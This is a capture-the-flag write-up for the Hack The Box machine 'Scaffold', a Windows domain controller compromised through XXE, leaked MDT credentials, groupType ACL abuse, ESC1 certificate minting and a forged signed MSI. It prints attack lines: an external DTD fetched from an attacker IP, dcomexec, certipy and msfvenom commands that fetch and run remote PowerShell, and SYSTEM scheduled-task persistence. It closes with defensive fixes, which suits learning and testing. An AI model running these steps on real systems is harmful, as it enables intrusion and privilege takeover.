# Scaffold: Technical Writeup (Public Copy)

**Target:** HTB Scaffold, Medium Windows (a Server 2022 domain controller running a Microsoft Deployment Toolkit install, a package approval portal and a SYSTEM deployment service) · **Authorized lab exercise only**
**Chain:** the MDT monitoring endpoint accepts an XML settings document from an unauthenticated caller and parses it with a live resolver, so an external DTD turns the row into a file read. The deployment share's own configuration hands over a plaintext account password that is reused by a helpdesk user. That user sits below two ACLs that no directory tool displays: an identity management group holds the right to rewrite the `groupType` attribute, and two groups in the path are distribution groups whose ACEs and whose quarantine deny-right only take effect when that attribute says security. Five attribute writes later the account is a shell, the share's code signing keys crack, an ESC1 template mints a packaging certificate from a machine account, and a forged package is pushed through the portal. The SYSTEM deployment service claims it and installs it.

> Every step below was re-executed against the assigned lab host. Credentials, hashes, tokens and flag values are redacted.

## 1. Reconnaissance

One host, a wide TCP surface, and a certificate that names it as `dc.scaffold.htb`. Three services set the shape of the engagement:

- `445` and `389` identify a domain controller, so the directory is a target rather than a discovery problem.
- `443` serves an internal package portal over IIS, with role-based forms.
- `9800` and `9801` answer with the same `http.sys` signature as the portal but on non-standard ports: the Microsoft Deployment Toolkit Monitor, an event service and an OData endpoint.

Kerberos needs the clocks to agree. This host's clock ran about seven hours behind the attacking machine, so the tools were wrapped in a time shim (`libfaketime`) for the whole exercise rather than fighting each request.

## 2. An XML surface with no authentication

The OData endpoint exposes a `Computers` collection with a free-form `Settings` string. No credentials are required to write to it:

```
POST /Monitor/Computers
{ "MacAddress": "<redacted>", "Settings": "<the XML document goes here>" }
```

Nothing happens until the monitor is asked for settings, at which point the event service loads the stored document and resolves it:

```
GET /Monitor/GetSettings?mac=<redacted>      ->  the service parses the stored Settings value
```

The parse is where the bug lives. `XmlDocument.LoadXml` is used with its default resolver, and DTD processing is left enabled, so anything the document references is fetched. Internal entity expansion is blocked on this host, which is the usual first test and the usual dead end. An **external** DTD passed as a parameter entity is not:

```
<!ENTITY % f SYSTEM "file:///C:/Windows/win.ini">
<!ENTITY % dtd SYSTEM "http://10.10.16.14:8000/evil.dtd">
%dtd;
```

The reader has a reach limit worth stating plainly, because it decides the rest of the chain. It runs as the monitoring service account and can read the deployment share and small text files under `C:\Windows`. It cannot read `C:\Software`, cannot read user profiles, and returns `400` when the leak URL grows past a few kilobytes, so large files are read in windows rather than whole.

## 3. The deployment share explains the estate

The same read reaches the MDT control folder, and the deployment share is the most valuable file store on the host:

- `Control\Bootstrap.ini` carries the deployment service account and its password in plaintext. The account is real but expired, which is exactly the kind of finding that looks like progress and is not.
- `CustomSettings.ini` carries the *deployment* account, which is live, and its password is one character away from the value in the same file. The decoy exists to punish search-and-paste: the string next to `UserPassword` in the bootstrap file is not the string that logs in.

That password is not the deployment account's alone. It is reused by a service account and by a helpdesk user, and both authenticated over SMB when tested:

```
nxc smb 10.129.246.248 -u r.wilson -p '<redacted>'      ->  [+] scaffold.htb\r.wilson
nxc smb 10.129.246.248 -u svc_deploy -p '<redacted>'    ->  [+] scaffold.htb\svc_deploy
```

Neither account can read `C$`, `DeploymentShare$` or `Y$`. They are useful for one thing only: directory writes.

## 4. The ACL state that directory tooling does not show

Enumeration from the helpdesk user produces a directory that looks close to a dead end. The interesting objects are two groups whose `groupType` values are unusual, and which are therefore absent from the graph view that most tooling draws:

| Group | `groupType` | Consequence |
|---|---|---|
| `IT` | `0x80000002` (security, global) | The identity management group holds a `WriteProperty` ACE on `groupType` scoped to these two objects |
| `Quarantined_Accounts` | `0x80000008` (distribution, universal) | A deny-network-logon right is bound to its SID, and it does nothing while the group is a distribution group |

Two more ACL relationships complete the path:

- The helpdesk group holds `GenericWrite` over a quarantined user, `m.carter`. That is enough to clear the `ACCOUNTDISABLE` bit, and the account's password is stored in its own `description` by the helpdesk process that quarantined it.
- The `IT` group holds `AddSelf` on `Endpoint Remote Management`, the group that carries remote management rights.

The object-scoped `WriteProperty` on a single attribute is what makes this chain invisible: a review of group membership and of generic permissions sees nothing, because the permission is over an attribute value, not over an object.

## 5. Five writes and a shell

The chain is short, but the order matters, and each step is a property write over LDAP:

1. As `svc_deploy`, rewrite `groupType` on `IT` to the security value. The ACE that permits this is scoped to the attribute on that object, and it is only meaningful once the group is a security group.
2. As `r.wilson`, add self to the helpdesk group, which is what carries the `GenericWrite` over the quarantined user.
3. Rewrite `groupType` on `Quarantined_Accounts` to the distribution value. The quarantine deny-right is bound to that SID, and a distribution group's SID is not placed in an access token, so the deny stops matching.
4. Clear `ACCOUNTDISABLE` on `m.carter` and read the password from its description.
5. As `m.carter`, self-add to `Endpoint Remote Management`, then connect. WinRM refuses this account even though `5985` is listening, because the deny right is still evaluated for network logons that originate from a service. DCOM does not refuse it:

```
dcomexec.py -object MMC20 scaffold.htb/m.carter:'<redacted>'@10.129.246.248 'cmd /c whoami'
scaffold\m.carter
```

Command execution through `MMC20.Application` is slower and noisier than a WinRM shell, and it is the difference between a directory finding and a working foothold.

## 6. A signing identity, from two weak files and one template

The deployment share holds two development code-signing bundles, `InternalCodeSigning_01.pfx` and `InternalCodeSigning_02.pfx`. Both use passwords that fall to a short wordlist, and both authenticate to the directory over PKINIT as a developer account. That buys the portal's *upload* role, which is necessary but not sufficient: a package also needs a validator's approval, and the validator is a different human.

The second half of the identity comes from the certificate templates. `PackagingCodeSigning` is published to `Domain Computers`, allows the enrollee to supply the subject, and chains to the domain CA. That is ESC1, and the enrolled identity does not have to be a computer that exists for a good reason:

```
certipy req -u 'DEVBOX$' -hashes <redacted> -ca scaffold-DC-CA \
    -template PackagingCodeSigning -upn 'CN=Package_Developers' ...
```

The result is a client certificate whose subject reads `CN=Package_Developers`, issued by the domain CA. It is the identity the portal's trust configuration is looking for:

```
TrustedCert.SubjectMustContain = CN=Package_Developers
TrustedCert.IssuerMustContain  = scaffold-DC-CA
```

Both conditions are substring matches on a name and on an issuer. Nothing in the check requires the certificate to belong to a package signing service, and nothing requires the private key to live anywhere in particular.

## 7. Forging the package

The portal accepts MSI packages and inspects their metadata and signature before staging them. Everything it inspects is attacker-controlled, so the package is built to look like the upgrade the estate is already waiting for:

- the identity properties are retargeted with `msitools` so the file claims an existing product (`ProductCode`, `ProductName`, `Manufacturer`, `ProductVersion`)
- the payload is added as the installer's own custom action, so the deployment service executes it during the install
- the file is signed with the certificate from the previous section

One pitfall cost real time and is worth recording. An `msfvenom` `windows/x64/exec` payload with a nested `powershell -c "iex(iwr ...)"` command line is silently truncated at the inner quote. The extracted payload showed the command ending mid-word. The fix is to pass the script as `-EncodedCommand` with a base64 UTF-16LE blob, which is a single token with no quotes to mangle:

```
msfvenom -p windows/x64/exec CMD="powershell -nop -w hidden -ep bypass -EncodedCommand <base64>" -f msi -o pkg.msi
msiinfo extract pkg.msi Binary.Payload | grep -a EncodedCommand      # verify, do not assume
```

Signing is the last step and the easiest:

```
osslsigncode sign -pkcs12 devbox_lab.pfx -pass '<redacted>' -h sha256 \
    -n "Package Developer" -i "Package Developers" -in pkg.msi -out pkg_signed.msi
```

## 8. The pipeline decides, not the operator

Two roles are needed and both are obtained legitimately within the exercise: the developer uploads, the validator approves. Approval is a form post with an antiforgery token taken from the review page, and it sets four validation flags: signature, hash, identity and metadata. Once approved, the file is moved from `Incoming` to `Ready`, and a SYSTEM service watches that directory.

This is where the engagement stalled for a long time, and the reason is worth stating because it is a general property of pipeline gates rather than a quirk of this box. A package that matched the requested product's identity *and* its version sat in `Ready` indefinitely, with no engine activity at all, on two separate instances of the host. A package with the **same** identity and a version one step higher was claimed within about two minutes:

```
REQ 10.129.246.248  [-]  "GET /root2.ps1 HTTP/1.1" 200 -      <- the deployment service fetching the payload
```

The gate was never broken. The service was comparing the requested version against what is installed, and refusing to act on a package that would not change anything, so the only edit required was a version bump in the MSI property table. The lesson generalises: when a deployment pipeline appears idle, the question is not whether it is running but whether the artefact is *actionable* by its rules.

## 9. SYSTEM, and a payload that keeps reporting

The install executes the custom action as `NT AUTHORITY\SYSTEM`:

```
HB1 nt authority\system @ DC
```

The flags are the administrator's desktop file and the helpdesk user's profile file, both read by the SYSTEM process. The delivery was made reliable rather than one-shot, because a single download is fragile across a service that runs once: the payload posts a heartbeat first, copies what it reads to a world-readable path in two locations, and registers a SYSTEM scheduled task that repeats every two minutes. That last part paid for itself immediately, since it produced repeated independent confirmations of the same two values rather than one unverifiable report.

## 10. What the box is actually about

Five boundaries drawn in the wrong place, and not one of them defeated by a tool:

- XML is parsed by an unauthenticated endpoint with a live resolver, so a settings row in a database becomes an arbitrary file read
- a deployment share stores live credentials in plaintext next to a decoy, and the same password is reused across a service account and a human account
- permissions over group *attributes* convert distribution groups into security groups, which switches on ACEs and switches off deny rights, and no membership review can see it
- a certificate template lets any machine in the domain mint an identity whose subject string is a trust condition for the deployment pipeline
- the pipeline verifies a display name, a version and a signature, all of which an attacker holding a minted certificate can produce

The corresponding fixes are unglamorous and cheap: parse configuration with no resolver and no DTD processing, keep credentials in a managed store with unique identities, alert on `groupType` changes and on writes to attributes referenced by ACEs, restrict enrolment subjects and require approval on signing templates, and pin the artefact a deployment is willing to install by hash rather than by name and version.

The reporting artefacts for this box are the writeup you are reading, a PoC that reproduces each phase with no hardcoded secrets, and a stakeholder report that frames the same findings in business terms.
